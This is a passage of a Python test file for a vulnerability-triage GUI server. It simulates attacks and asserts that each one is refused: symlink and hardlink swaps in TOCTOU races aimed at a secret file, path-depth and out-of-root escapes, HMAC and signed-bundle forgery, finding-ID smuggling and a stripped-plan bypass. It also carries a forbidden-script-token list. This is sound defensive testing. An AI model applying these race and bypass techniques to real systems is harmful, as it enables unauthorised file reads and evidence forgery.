            ("artifacts/linux-edge/stream.ndjson", b'{"archive_ndjson":true}\n'),
            ("artifacts/d1/d2/d3/d4/d5/d6/max_depth.jsonl", b'{"archive_max":true}\n'),
            ("artifacts/d1/d2/d3/d4/d5/d6/d7/too_deep.jsonl", b'{"archive_too_deep":true}\n'),
        ):
            ti = tarfile.TarInfo(name=rel_name)
            ti.size = len(payload)
            tf.addfile(ti, io.BytesIO(payload))

    cfg = GuiServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token

        for ref_name in ("nested_bundle", "nested_bundle.tar.gz"):
            st, body = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": ref_name, "rel_path": "artifacts/linux-edge/sub/logs/events.jsonl"},
            )
            assert st == 200 and body["ok"] is True
            avail = body["result"]["available_files"]
            assert "artifacts/linux-edge/sub/logs/events.jsonl" in avail
            assert "artifacts/linux-edge/stream.ndjson" in avail
            assert "artifacts/d1/d2/d3/d4/d5/d6/max_depth.jsonl" in avail
            assert "artifacts/d1/d2/d3/d4/d5/d6/d7/too_deep.jsonl" not in avail
            assert "artifacts/linux-edge/sym_dir/leak.jsonl" not in avail

            st_nd, body_nd = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": ref_name, "rel_path": "artifacts/linux-edge/stream.ndjson"},
            )
            assert st_nd == 200 and body_nd["ok"] is True

            st_max, body_max = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": ref_name, "rel_path": "artifacts/d1/d2/d3/d4/d5/d6/max_depth.jsonl"},
            )
            assert st_max == 200 and body_max["ok"] is True

            # Depth > 8 rejected fail-closed
            st_deep, body_deep = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": ref_name, "rel_path": "artifacts/d1/d2/d3/d4/d5/d6/d7/too_deep.jsonl"},
            )
            assert st_deep == 400 and body_deep["ok"] is False

        # LENS-C-08: Symlink subdir inside artifacts/ fails closed whole-bundle (parity with .tar.gz & verify)
        sym_dir = bundle / "artifacts" / "linux-edge" / "sym_dir"
        os.symlink(outside_leak_dir, sym_dir)
        try:
            st_sib, body_sib = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": "nested_bundle", "rel_path": "artifacts/linux-edge/sub/logs/events.jsonl"},
            )
            assert st_sib == 400 and body_sib["ok"] is False
            assert "symlink" in body_sib["error"].lower()

            st_sym, body_sym = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": "nested_bundle", "rel_path": "artifacts/linux-edge/sym_dir/leak.jsonl"},
            )
            assert st_sym == 400 and body_sym["ok"] is False
            assert "symlink" in body_sym["error"].lower()
        finally:
            sym_dir.unlink()

        # F-PR-01a: TOCTOU race — target gains a hardlink AFTER lstat and BEFORE os.open (same inode, nlink 1 -> 2)
        real_open = os.open
        toctou_secret = ws_dir / "secret_target.txt"
        toctou_secret.write_text("sensitive-secret\n", encoding="utf-8")
        extra_link = ws_dir / "toctou_extra_link.jsonl"
        hook_fired = {"inplace": False, "swap_hl": False, "swap_ino": False}

        def _open_adds_inplace_hardlink(path_str: Any, flags: int, *args: Any, **kwargs: Any) -> int:
            if not hook_fired["inplace"] and str(path_str) == str(events_jsonl):
                hook_fired["inplace"] = True
                os.link(events_jsonl, extra_link)
            return real_open(path_str, flags, *args, **kwargs)

        with monkeypatch.context() as mp:
            mp.setattr(gth_mod.os, "open", _open_adds_inplace_hardlink)
            st_t1, body_t1 = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": "nested_bundle", "rel_path": "artifacts/linux-edge/sub/logs/events.jsonl"},
            )
        assert hook_fired["inplace"] is True
        assert st_t1 == 400 and body_t1["ok"] is False
        assert "hardlinked" in body_t1["error"].lower()
        extra_link.unlink(missing_ok=True)

        # F-PR-01b: TOCTOU race — target unlinked & swapped with hardlink to secret AFTER lstat and BEFORE os.open
        def _open_swaps_to_hardlink_secret(path_str: Any, flags: int, *args: Any, **kwargs: Any) -> int:
            if not hook_fired["swap_hl"] and str(path_str) == str(events_jsonl):
                hook_fired["swap_hl"] = True
                events_jsonl.unlink()
                os.link(toctou_secret, events_jsonl)
            return real_open(path_str, flags, *args, **kwargs)

        with monkeypatch.context() as mp:
            mp.setattr(gth_mod.os, "open", _open_swaps_to_hardlink_secret)
            st_t2, body_t2 = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": "nested_bundle", "rel_path": "artifacts/linux-edge/sub/logs/events.jsonl"},
            )
        assert hook_fired["swap_hl"] is True
        assert st_t2 == 400 and body_t2["ok"] is False
        assert "hardlinked" in body_t2["error"].lower()

        # Restore clean regular file with nlink == 1
        events_jsonl.unlink()
        events_jsonl.write_text('{"event":"clean_restored"}\n', encoding="utf-8")

        # F-PR-01c: TOCTOU race — target swapped with a different non-hardlinked inode AFTER lstat and BEFORE os.open
        replacement_src = ws_dir / "replacement_temp.jsonl"
        replacement_src.write_text('{"swapped":"different_inode"}\n', encoding="utf-8")

        def _open_swaps_to_new_inode(path_str: Any, flags: int, *args: Any, **kwargs: Any) -> int:
            if not hook_fired["swap_ino"] and str(path_str) == str(events_jsonl):
                hook_fired["swap_ino"] = True
                os.replace(replacement_src, events_jsonl)
            return real_open(path_str, flags, *args, **kwargs)

        with monkeypatch.context() as mp:
            mp.setattr(gth_mod.os, "open", _open_swaps_to_new_inode)
            st_t3, body_t3 = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": "nested_bundle", "rel_path": "artifacts/linux-edge/sub/logs/events.jsonl"},
            )
        assert hook_fired["swap_ino"] is True
        assert st_t3 == 400 and body_t3["ok"] is False
        assert "toctou" in body_t3["error"].lower() or "inode" in body_t3["error"].lower()

        # F-PR-01d: TOCTOU race — target swapped to symlink AFTER lstat and BEFORE os.open (O_NOFOLLOW catches ELOOP)
        hook_sym = {"fired": False}

        def _open_swaps_to_symlink(path_str: Any, flags: int, *args: Any, **kwargs: Any) -> int:
            if not hook_sym["fired"] and str(path_str) == str(events_jsonl):
                hook_sym["fired"] = True
                events_jsonl.unlink()
                os.symlink(toctou_secret, events_jsonl)
            return real_open(path_str, flags, *args, **kwargs)

        with monkeypatch.context() as mp:
            mp.setattr(gth_mod.os, "open", _open_swaps_to_symlink)
            st_t4, body_t4 = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": "nested_bundle", "rel_path": "artifacts/linux-edge/sub/logs/events.jsonl"},
            )
        assert hook_sym["fired"] is True
        assert st_t4 == 400 and body_t4["ok"] is False
        assert "symlink" in body_t4["error"].lower()

        # F-PR-01e: Oversized regular artifact (> _MAX_INSPECT_BYTES) rejected fail-closed without unbounded read
        events_jsonl.unlink()
        oversized = bundle / "artifacts" / "linux-edge" / "oversized.jsonl"
        oversized.write_bytes(b"x" * (gth_mod._MAX_INSPECT_BYTES + 16))
        st_ov, body_ov = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"bundle_dir": "nested_bundle", "rel_path": "artifacts/linux-edge/oversized.jsonl"},
        )
        assert st_ov == 400 and body_ov["ok"] is False
        assert "byte limit" in body_ov["error"].lower()


def test_gui_verify_refuses_unsigned_unregistered_backfill_and_out_of_scope_plan(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """F-PR-03: Unregistered VERIFIED backfill requires verified HMAC + plan/manifest parity + DB runs/findings membership."""
    ws_dir = tmp_path / "ws_fpr03"
    db_path = _seed_bod_3day_db(ws_dir)

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    with VppDatabase(db_path, read_only=True) as ro_db:
        base_plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)

    # 1. Unsigned unregistered external bundle (existing is None in triage_runs)
    unreg_unsigned_plan = json.loads(json.dumps(base_plan))
    unreg_unsigned_plan["triage_id"] = "trg_v1_1111111111111111"
    unreg_unsigned_dir = ws_dir / "unreg_unsigned"
    pack_triage_evidence(
        plan=unreg_unsigned_plan,
        artifacts_source=clean_art,
        output_dir=unreg_unsigned_dir,
        hmac_key=None,
    )

    # 2. Signed unregistered bundle with valid run_id and findings in DB
    hmac_secret = "fpr03-verified-hmac-secret-2026"
    unreg_signed_plan = json.loads(json.dumps(base_plan))
    unreg_signed_plan["triage_id"] = "trg_v1_2222222222222222"
    unreg_signed_dir = ws_dir / "unreg_signed"
    signed_manifest = pack_triage_evidence(
        plan=unreg_signed_plan,
        artifacts_source=clean_art,
        output_dir=unreg_signed_dir,
        hmac_key=hmac_secret,
    )

    # 3. Signed unregistered bundle pointing to a non-existent run_id
    ghost_run_plan = json.loads(json.dumps(base_plan))
    ghost_run_plan["triage_id"] = "trg_v1_3333333333333333"
    ghost_run_plan["run_id"] = "run-does-not-exist-999"
    ghost_run_dir = ws_dir / "unreg_ghost_run"
    pack_triage_evidence(
        plan=ghost_run_plan,
        artifacts_source=clean_art,
        output_dir=ghost_run_dir,
        hmac_key=hmac_secret,
    )

    # 4. Signed unregistered bundle referencing an out-of-scope finding_id not in DuckDB findings
    forged_finding_plan = json.loads(json.dumps(base_plan))
    forged_finding_plan["triage_id"] = "trg_v1_4444444444444444"
    forged_finding_plan["targets"][0]["finding_ids"] = ["f-forged-999"]
    forged_finding_plan["target_finding_ids"] = ["f-forged-999"]
    forged_finding_plan["scope"]["finding_ids"] = ["f-forged-999"]
    forged_finding_dir = ws_dir / "unreg_forged_finding"
    pack_triage_evidence(
        plan=forged_finding_plan,
        artifacts_source=clean_art,
        output_dir=forged_finding_dir,
        hmac_key=hmac_secret,
    )

    cfg = GuiServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token
        origin = f"http://127.0.0.1:{port}"

        # Attack 1: Unsigned unregistered bundle -> refused for record_in_db=True
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "unreg_unsigned", "require_hmac": False, "record_in_db": True},
            origin=origin,
        )
        assert st == 400 and body["ok"] is False
        assert "hmac" in body["error"].lower()
        with VppDatabase(db_path, read_only=True) as ro_db:
            assert get_triage_run(ro_db, triage_id="trg_v1_1111111111111111") is None

        # Attack 2: Signed unregistered bundle without HMAC key configured -> refused
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "unreg_signed", "require_hmac": False, "record_in_db": True},
            origin=origin,
        )
        assert st == 400 and body["ok"] is False
        assert "hmac" in body["error"].lower()
        with VppDatabase(db_path, read_only=True) as ro_db:
            assert get_triage_run(ro_db, triage_id="trg_v1_2222222222222222") is None

        # Configure valid HMAC key in server env
        monkeypatch.setenv(TRIAGE_HMAC_ENV, hmac_secret)

        # Attack 3: Signed unregistered bundle with non-existent run_id -> refused
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "unreg_ghost_run", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st == 400 and body["ok"] is False
        assert "does not exist" in body["error"].lower()
        with VppDatabase(db_path, read_only=True) as ro_db:
            assert get_triage_run(ro_db, triage_id="trg_v1_3333333333333333") is None

        # Attack 4: Signed unregistered bundle with out-of-scope finding_id -> refused
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "unreg_forged_finding", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st == 400 and body["ok"] is False
        assert "not found in duckdb findings" in body["error"].lower()
        with VppDatabase(db_path, read_only=True) as ro_db:
            assert get_triage_run(ro_db, triage_id="trg_v1_4444444444444444") is None

        # Attack 5: Plan-vs-manifest scope parity mismatch & malformed empty strings / missing HMAC digest -> refused
        gui_app = VppGuiApp(cfg)
        mismatched_manifest = json.loads(json.dumps(signed_manifest))
        mismatched_manifest["scope"]["cves"] = ["CVE-2099-99999"]
        with pytest.raises(ValueError, match="disagrees with manifest scope"):
            gui_app._record_gui_triage_evidence_to_db(
                run_id="run-gui-triage-01",
                triage_id="trg_v1_2222222222222222",
                plan=unreg_signed_plan,
                manifest=mismatched_manifest,
                status="VERIFIED",
                event_type="TRIAGE_EVIDENCE_VERIFIED",
                bundle_path=str(unreg_signed_dir),
                require_existing_digest_match=True,
                hmac_verified=True,
            )

        empty_str_manifest = json.loads(json.dumps(signed_manifest))
        empty_str_manifest["scope"]["finding_ids"].append("   ")
        with pytest.raises(ValueError, match="non-empty strings"):
            gui_app._record_gui_triage_evidence_to_db(
                run_id="run-gui-triage-01",
                triage_id="trg_v1_2222222222222222",
                plan=unreg_signed_plan,
                manifest=empty_str_manifest,
                status="VERIFIED",
                event_type="TRIAGE_EVIDENCE_VERIFIED",
                bundle_path=str(unreg_signed_dir),
                require_existing_digest_match=True,
                hmac_verified=True,
            )

        missing_mac_manifest = json.loads(json.dumps(signed_manifest))
        missing_mac_manifest["integrity"]["hmac_sha256"] = ""
        with pytest.raises(ValueError, match="HMAC-SHA256"):
            gui_app._record_gui_triage_evidence_to_db(
                run_id="run-gui-triage-01",
                triage_id="trg_v1_2222222222222222",
                plan=unreg_signed_plan,
                manifest=missing_mac_manifest,
                status="VERIFIED",
                event_type="TRIAGE_EVIDENCE_VERIFIED",
                bundle_path=str(unreg_signed_dir),
                require_existing_digest_match=True,
                hmac_verified=True,
            )

        # Attack 6: Cross-run / wrong-asset (asset_id, finding_id) pair smuggling -> refused
        with VppDatabase(db_path, read_only=False) as rw_seed:
            rw_seed.execute(
                "INSERT OR REPLACE INTO runs (run_id, created_at_utc, vpp_version, profile) VALUES (?, ?, ?, ?)",
                ["run-other-02", "2026-06-16T00:00:00Z", "2.2.0", "bod-26-04"],
            )
            rw_seed.execute(
                """
                INSERT OR REPLACE INTO findings (
                    run_id, finding_id, asset_id, scoring_track, primary_cve,
                    cves_json, cwes_json, title, description, solution, affected_port,
                    protocol, service_name, location_uri, package_purl, scanner_severity,
                    detection_mode, signal_reliability, source_format
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    "run-gui-triage-01",
                    "f-second-asset-02",
                    "ast-linux-edge-02",
                    "cve_threat",
                    "CVE-2024-21626",
                    json.dumps(["CVE-2024-21626"]),
                    json.dumps(["CWE-200"]),
                    "Second host finding",
                    "Second host",
                    "Upgrade",
                    443,
                    "tcp",
                    "https",
                    "https://edge-linux-02.prod.test/",
                    "pkg:deb/ubuntu/runc@1.1.10",
                    "Critical",
                    "credentialed_host",
                    1.0,
                    "nessus",
                ],
            )
        # Swap asset_id/finding_id pair: ast-linux-edge-01 paired with f-second-asset-02 (belongs to ast-linux-edge-02)
        swapped_plan = json.loads(json.dumps(unreg_signed_plan))
        swapped_plan["triage_id"] = "trg_v1_5555555555555555"
        swapped_plan["targets"][0]["finding_ids"] = ["f-second-asset-02"]
        swapped_plan["target_finding_ids"] = ["f-second-asset-02"]
        swapped_plan["scope"]["finding_ids"] = ["f-second-asset-02"]
        swapped_manifest = json.loads(json.dumps(signed_manifest))
        swapped_manifest["triage_id"] = "trg_v1_5555555555555555"
        swapped_manifest["scope"]["finding_ids"] = ["f-second-asset-02"]
        with pytest.raises(ValueError, match="not found in DuckDB findings"):
            gui_app._record_gui_triage_evidence_to_db(
                run_id="run-gui-triage-01",
                triage_id="trg_v1_5555555555555555",
                plan=swapped_plan,
                manifest=swapped_manifest,
                status="VERIFIED",
                event_type="TRIAGE_EVIDENCE_VERIFIED",
                bundle_path=str(unreg_signed_dir),
                require_existing_digest_match=True,
                hmac_verified=True,
            )

        # Cross-run smuggling: real run-other-02 exists in runs, but finding belongs to run-gui-triage-01
        cross_run_plan = json.loads(json.dumps(unreg_signed_plan))
        cross_run_plan["triage_id"] = "trg_v1_6666666666666666"
        cross_run_plan["run_id"] = "run-other-02"
        cross_run_manifest = json.loads(json.dumps(signed_manifest))
        cross_run_manifest["triage_id"] = "trg_v1_6666666666666666"
        cross_run_manifest["run_id"] = "run-other-02"
        with pytest.raises(ValueError, match="not found in DuckDB findings"):
            gui_app._record_gui_triage_evidence_to_db(
                run_id="run-other-02",
                triage_id="trg_v1_6666666666666666",
                plan=cross_run_plan,
                manifest=cross_run_manifest,
                status="VERIFIED",
                event_type="TRIAGE_EVIDENCE_VERIFIED",
                bundle_path=str(unreg_signed_dir),
                require_existing_digest_match=True,
                hmac_verified=True,
            )

        # Happy Path 1: Legitimate HMAC-verified unregistered bundle matching DuckDB runs & findings SUCCEEDS
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "unreg_signed", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st == 200 and body["ok"] is True
        assert body["result"]["recorded_in_db"] is True
        with VppDatabase(db_path, read_only=True) as ro_db:
            row = get_triage_run(ro_db, triage_id="trg_v1_2222222222222222", run_id="run-gui-triage-01")
            assert row is not None and row["status"] == "VERIFIED"

        # Happy Path 2 + F-PR-03-BYPASS gate:
        # Local registered PLANNED row MUST refuse PLANNED -> VERIFIED promotion from a stripped-plan bundle,
        # while normal local unsigned plan -> pack -> verify STILL WORKS.
        monkeypatch.delenv(TRIAGE_HMAC_ENV, raising=False)
        st, body = _rpc_post(
            port, csrf, "gui_create_triage_plan", {"run_id": "run-gui-triage-01", "output_dir": "kits/local_unsigned"}
        )
        assert st == 200 and body["ok"] is True
        local_tid = body["result"]["triage_id"]

        # Attack 7 (F-PR-03-BYPASS): Pack a separate bundle for local_tid, strip triage_plan.json + reseal SHA256SUMS,
        # and try to promote the existing PLANNED row directly to VERIFIED -> MUST fail closed (HTTP 400).
        with VppDatabase(db_path, read_only=True) as ro_db:
            planned_row = get_triage_run(ro_db, triage_id=local_tid, run_id="run-gui-triage-01")
            assert planned_row is not None and planned_row["status"] == "PLANNED"
            local_plan = dict(planned_row["plan"])
        stripped_dir = ws_dir / "stripped_plan_bundle"
        pack_triage_evidence(
            plan=local_plan,
            artifacts_source=clean_art,
            output_dir=stripped_dir,
            hmac_key=None,
        )
        (stripped_dir / "triage_plan.json").unlink()
        sha_path = stripped_dir / "SHA256SUMS"
        kept_lines = [
            ln for ln in sha_path.read_text(encoding="utf-8").splitlines()
            if ln.strip() and not ln.rstrip().endswith("  triage_plan.json")
        ]
        new_sha_bytes = ("\n".join(kept_lines) + "\n").encode("utf-8")
        sha_path.write_bytes(new_sha_bytes)
        man_path = stripped_dir / "triage_evidence_manifest.json"
        man_obj = json.loads(man_path.read_text(encoding="utf-8"))
        man_obj["integrity"]["sha256sums_sha256"] = hashlib.sha256(new_sha_bytes).hexdigest()
        man_path.write_text(json.dumps(man_obj, indent=2, sort_keys=True) + "\n", encoding="utf-8")

        st_strip, body_strip = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "stripped_plan_bundle", "require_hmac": False, "record_in_db": True},
            origin=origin,
        )
        assert st_strip == 400 and body_strip["ok"] is False
        assert "triage_plan.json" in body_strip["error"].lower()
        # Also verify direct defense-in-depth inside _record_gui_triage_evidence_to_db when existing is PLANNED and plan=None
        with pytest.raises(ValueError, match="without verified sealed triage_plan.json"):
            gui_app._record_gui_triage_evidence_to_db(
                run_id="run-gui-triage-01",
                triage_id=local_tid,
                plan=None,
                manifest=man_obj,
                status="VERIFIED",
                event_type="TRIAGE_EVIDENCE_VERIFIED",
                bundle_path=str(stripped_dir),
                require_existing_digest_match=True,
                hmac_verified=False,
            )
        with VppDatabase(db_path, read_only=True) as ro_db:
            still_planned = get_triage_run(ro_db, triage_id=local_tid, run_id="run-gui-triage-01")
            assert still_planned is not None and still_planned["status"] == "PLANNED"

        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {"plan": local_tid, "artifacts_dir": "clean_arts", "output_dir": "triage_evidence/local_unsigned"},
        )
        assert st == 200 and body["ok"] is True

        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "triage_evidence/local_unsigned", "require_hmac": False, "record_in_db": True},
            origin=origin,
        )
        assert st == 200 and body["ok"] is True
        assert body["result"]["recorded_in_db"] is True
        with VppDatabase(db_path, read_only=True) as ro_db:
            local_row = get_triage_run(ro_db, triage_id=local_tid, run_id="run-gui-triage-01")
            assert local_row is not None and local_row["status"] == "VERIFIED"


def test_gui_default_startup_without_workspace_enforces_triage_read_roots(
    tmp_path: Path,
) -> None:
    """F-PR-05: Even when vpp gui starts without --workspace-root (enforce_roots_on_read=False), triage RPCs enforce allowed_roots."""
    ws_dir = tmp_path / "ws_default_no_wsroot"
    db_path = _seed_bod_3day_db(ws_dir)

    in_root_arts = ws_dir / "in_root_arts"
    in_root_arts.mkdir(parents=True)
    (in_root_arts / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (in_root_arts / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (in_root_arts / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (in_root_arts / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (in_root_arts / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (in_root_arts / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    # Out-of-root host directories/files (sibling of ws_dir, outside db_path.parent)
    outside_dir = tmp_path / "outside_host_files"
    outside_bundle = outside_dir / "bundle"
    outside_bundle.mkdir(parents=True)
    (outside_bundle / "PLAYBOOK.md").write_text("# Outside host secret\n", encoding="utf-8")
    outside_arts = outside_dir / "arts"
    outside_arts.mkdir(parents=True)
    (outside_arts / "linux_processes.json").write_text('{"secret": true}\n', encoding="utf-8")

    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)
    outside_plan = outside_dir / "triage_plan.json"
    outside_plan.write_text(json.dumps(plan), encoding="utf-8")

    # Default GuiServerConfig WITHOUT workspace_root (mirrors `vpp gui --db ... --no-open`)
    cfg = GuiServerConfig(db_path=db_path, allow_write=True, workspace_root=None)
    app = VppGuiApp(cfg)
    assert app.pfh.enforce_roots_on_read is False
    assert ws_dir.resolve() in app.pfh.allowed_roots

    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token
        origin = f"http://127.0.0.1:{port}"

        # 1. gui_inspect_triage_artifact MUST reject out-of-root bundle_dir
        st, body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": str(outside_bundle)}
        )
        assert st == 400 and body["ok"] is False
        assert "outside allowed" in body["error"].lower()

        # 2. gui_verify_triage_bundle MUST reject out-of-root target
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": str(outside_bundle), "record_in_db": False},
            origin=origin,
        )
        assert st == 400 and body["ok"] is False
        assert "outside allowed" in body["error"].lower()

        # Create in-root plan so we can probe gui_pack_triage_evidence with out-of-root inputs
        st, body = _rpc_post(
            port, csrf, "gui_create_triage_plan", {"run_id": "run-gui-triage-01", "output_dir": "kits/in_root"}
        )
        assert st == 200 and body["ok"] is True
        tid = body["result"]["triage_id"]

        # 3a. gui_pack_triage_evidence MUST reject out-of-root artifacts_dir
        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {"plan": tid, "artifacts_dir": str(outside_arts), "output_dir": "triage_evidence/blocked_arts"},
        )
        assert st == 400 and body["ok"] is False
        assert "outside allowed" in body["error"].lower()

        # 3b. gui_pack_triage_evidence MUST reject out-of-root plan path
        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {"plan": str(outside_plan), "artifacts_dir": "in_root_arts", "output_dir": "triage_evidence/blocked_plan"},
        )
        assert st == 400 and body["ok"] is False
        assert "outside allowed" in body["error"].lower()

        # 4. In-root pack, inspect, and verify MUST continue to succeed cleanly
        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {"plan": tid, "artifacts_dir": "in_root_arts", "output_dir": "triage_evidence/in_root_ok"},
        )
        assert st == 200 and body["ok"] is True

        st, body = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"bundle_dir": "triage_evidence/in_root_ok", "rel_path": "TRIAGE_REPORT.md"},
        )
        assert st == 200 and body["ok"] is True

        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {"target": "triage_evidence/in_root_ok", "record_in_db": True},
            origin=origin,
        )
        assert st == 200 and body["ok"] is True


def test_tab8_preserves_same_run_state_displays_ioc_rel_path_and_caps_markdown_dom() -> None:
    """F-PR-09: Tab 8 preserves same-run state, renders IOC rel_path/evidence_excerpt, caps Markdown DOM, and stays < 200KB."""
    forbidden = (
        "innerHTML",
        "outerHTML",
        "insertAdjacentHTML",
        "document.write",
        "http://",
        "https://",
        "eval(",
        "new Function",
    )
    for mode in ("mcp", "loopback", "static-simulator"):
        for allow_write in (False, True):
            doc = render_workbench_html(mode=mode, csrf_token="tok-fpr09", allow_write=allow_write)
            size_b = len(doc.encode("utf-8"))
            assert size_b < 200_000, f"{mode} allow_write={allow_write} exceeded 200KB: {size_b}"
            for tok in forbidden:
                assert tok not in doc, f"Forbidden token {tok!r} found in {mode} HTML"

    # Extract script cleanly via HTMLParser and verify syntax + behavioral execution in Node.js
    class _ScriptExtractor(HTMLParser):
        def __init__(self) -> None:
            super().__init__(convert_charrefs=False)
            self._in_script = False
            self._buf: list[str] = []
            self.scripts: list[str] = []

        def handle_starttag(self, tag: str, attrs: list[tuple[str, Optional[str]]]) -> None:
            if tag.lower() == "script":
                self._in_script = True
                self._buf = []

        def handle_data(self, data: str) -> None:
            if self._in_script:
                self._buf.append(data)

        def handle_endtag(self, tag: str) -> None:
            if tag.lower() == "script" and self._in_script:
                self.scripts.append("".join(self._buf))
                self._in_script = False

    rendered = render_workbench_html(mode="loopback", csrf_token="tok-fpr09", allow_write=True)
    extractor = _ScriptExtractor()
    extractor.feed(rendered)
    extractor.close()
    assert len(extractor.scripts) == 1
    script_src = extractor.scripts[0]

    # Static structure checks (even if Node were unavailable)
    assert "var isRunSwitch = Boolean(state.runId && targetRunId && state.runId !== targetRunId);" in script_src
    assert "hit.rel_path || hit.artifact || hit.artifact_id" in script_src
    assert "hit.evidence_excerpt || hit.description || hit.rationale" in script_src
    assert "vpp-code-view" in script_src
    assert "262144" in script_src and "2000" in script_src

    node_bin = shutil.which("node")
    if node_bin:
        with tempfile.NamedTemporaryFile("w", suffix=".js", encoding="utf-8", delete=False) as fh:
            fh.write(script_src)
            js_path = Path(fh.name)
        try:
            chk = subprocess.run([node_bin, "--check", str(js_path)], capture_output=True, text=True)
            assert chk.returncode == 0, f"node --check failed: {chk.stderr}"
        finally:
            js_path.unlink(missing_ok=True)

        # Behavioral verification of loadLoopbackRunData, renderTriageInspector, and renderSafeMarkdown
        def _extract_fn(src: str, fn_name: str) -> str:
            marker = f"function {fn_name}("
            start = src.index(marker)
            depth = 0
            in_str: Optional[str] = None
            esc = False
            started = False
            for idx in range(start, len(src)):
                ch = src[idx]
                if in_str:
                    if esc:
                        esc = False
                    elif ch == "\\":
                        esc = True
                    elif ch == in_str:
                        in_str = None
                    continue
                if ch in ("'", '"'):
                    in_str = ch
                elif ch == "{":
                    depth += 1
                    started = True
                elif ch == "}":
                    depth -= 1
                    if started and depth == 0:
                        return src[start : idx + 1]
            raise AssertionError(f"Could not extract function {fn_name}")

        harness_js = "\n".join(
            [
                "function makeNode(tag) {",
                "  return {",
                "    tagName: String(tag).toUpperCase(),",
                "    className: '',",
                "    textContent: '',",
                "    value: '',",
                "    selected: false,",
                "    style: {},",
                "    children: [],",
                "    appendChild: function (c) { this.children.push(c); return c; },",
                "    addEventListener: function () {}",
                "  };",
                "}",
                "function collectText(n) {",
                "  if (!n) return '';",
                "  var parts = n.textContent ? [n.textContent] : [];",
                "  for (var i = 0; i < (n.children || []).length; i++) parts.push(collectText(n.children[i]));",
                "  return parts.join(' ');",
                "}",
                "function countNodes(n) {",
                "  var c = 1;",
                "  for (var i = 0; i < (n.children || []).length; i++) c += countNodes(n.children[i]);",
                "  return c;",
                "}",
                "var elems = {",
                "  'vpp-trg-res-banner': makeNode('div'),",
                "  'vpp-trg-file-sel': makeNode('select'),",
                "  'vpp-trg-raw-btn': makeNode('button'),",
                "  'vpp-trg-viewer': makeNode('div')",
                "};",
                "var document = {",
                "  createElement: makeNode,",
                "  createTextNode: function (t) { return { tagName: '#TEXT', textContent: String(t), children: [] }; },",
                "  getElementById: function (id) { return elems[id] || null; }",
                "};",
                "function el(tag, cls, txt) {",
                "  var n = makeNode(tag);",
                "  if (cls) n.className = cls;",
                "  if (txt !== undefined && txt !== null) n.textContent = String(txt);",
                "  return n;",
                "}",
                "function clearNode(n) { n.children = []; n.textContent = ''; }",
                "function unescMd(s) { return String(s || ''); }",
                "function selectTriageInspectorFile() {}",
                "function callServerTool() { return Promise.resolve({}); }",
                "function loadFindings() { return Promise.resolve({}); }",
                "var state = {",
                "  loadSeq: 0, runId: 'run-A', triageRawMode: false,",
